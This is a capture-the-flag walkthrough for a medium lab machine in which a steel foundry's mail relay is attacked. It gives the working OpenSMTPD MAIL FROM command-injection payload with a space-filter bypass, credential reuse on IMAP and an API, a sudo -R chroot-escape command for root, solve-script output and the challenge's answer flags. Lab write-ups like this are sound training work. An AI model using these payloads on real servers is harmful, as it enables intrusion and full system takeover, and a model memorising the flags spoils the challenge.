# Dead Letter (User + Root)

**Category:** Machines · **Difficulty:** Medium · **Author:** fr1d4y

> Ferromail, a steel foundry, still routes all of its internal mail through one relay box in the server room. IT says it "just works" and has not touched it in years. The new CISO is not convinced.

Ports: **25** SMTP (OpenSMTPD 6.6.1), **143** IMAP, **8223** API (gauge, flags). User and Root are separate labs.

## Bug chain
| Part | Bug | CVE |
|---|---|---|
| User | OpenSMTPD passes the `MAIL FROM` address to `/bin/sh` → command injection; the mailbox holds credentials reused on IMAP and the API | **CVE-2020-7247** |
| Root | sudo 1.9.14–1.9.17 accepts `-R <chroot>` for any user with any sudo rule → chroot escape | **CVE-2025-32463** |

## Step by step
**User**
1. `nc T 25`, `EHLO x`, `VRFY mailop` → the account exists.
2. Spaces are filtered, so use `${IFS}`: `MAIL FROM:<;cat${IFS}/var/mail/mailop>` → the mailbox comes back with `Temporary pass: M@il{CODE}pass` (CODE from `http://T:8223/hmi/code.png`).
3. Credential reuse on IMAP (`mailop` / `M@il<code>pass`) to read the mail.
4. `POST http://T:8223/api/login {"username":"mailop","password":"M@il<code>pass"}` → user flag + session.

**Root** (fresh Root lab)
5. `POST http://T:8223/api/escalate` with `X-Session` and `{"chroot":"/tmp/evil","suid":"bash","sudo_cmd":"sudo -R /tmp/evil -- bash -p"}` → root flag.

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
Tested runs:
```
[*] target 10.13.6.10
[*] SMTP: VRFY + MAIL FROM injection ...
   SMTP: 220 mail.ferromail.corp ESMTP OpenSMTPD 6.6.1
   SMTP: 250-mail.ferromail.corp
250-SIZE 10240000
250 HELP
   SMTP: 250 User mailop <mailop@ferromail.corp>
   SMTP: 550 5.1.2 AUTH invalid
   SMTP: 221 2.0.0 Bye
[*] IMAP: logging in as mailop / M@il2968pass ...
   Email snippet: From: sysadmin@ferromail.corp
To: mailop@ferromail.corp
Subject: Temporary password reset
Date: Mon, 07 Oct 2026 09:00:00 +0000

Hi mailop,

Your temp mail password has been reset.
Temporary p
[*] POST /api/login ...
[+] user.txt: OVERPASS{local_ferromail_user_7a9bad}
[*] POST /api/escalate (sudo -R CVE) ...
[+] root.txt: wrong instance: this is the USER lab. Start the Root challenge's own instance and repeat the chain there to get your root.txt flag.
[+] flag: OVERPASS{local_ferromail_user_7a9bad}
```
```
[*] target 10.13.7.10
[*] SMTP: VRFY + MAIL FROM injection ...
   SMTP: 220 mail.ferromail.corp ESMTP OpenSMTPD 6.6.1
   SMTP: 250-mail.ferromail.corp
250-SIZE 10240000
250 HELP
   SMTP: 250 User mailop <mailop@ferromail.corp>
   SMTP: 550 5.1.2 AUTH invalid
   SMTP: 221 2.0.0 Bye
[*] IMAP: logging in as mailop / M@il3264pass ...
   Email snippet: From: sysadmin@ferromail.corp
To: mailop@ferromail.corp
Subject: Temporary password reset
Date: Mon, 07 Oct 2026 09:00:00 +0000

Hi mailop,

Your temp mail password has been reset.
Temporary p
[*] POST /api/login ...
[+] user.txt: wrong instance: this is the ROOT lab. Your user.txt flag comes from the User challenge's instance.
[*] POST /api/escalate (sudo -R CVE) ...
[+] root.txt: OVERPASS{local_ferromail_root_80f85a}
[+] flag: OVERPASS{local_ferromail_root_80f85a}
```

## What a solve leaves
SMTP log with `MAIL FROM:<;…${IFS}…>`, IMAP login as `mailop`, `/api/login`, `/api/escalate` with `sudo -R`.
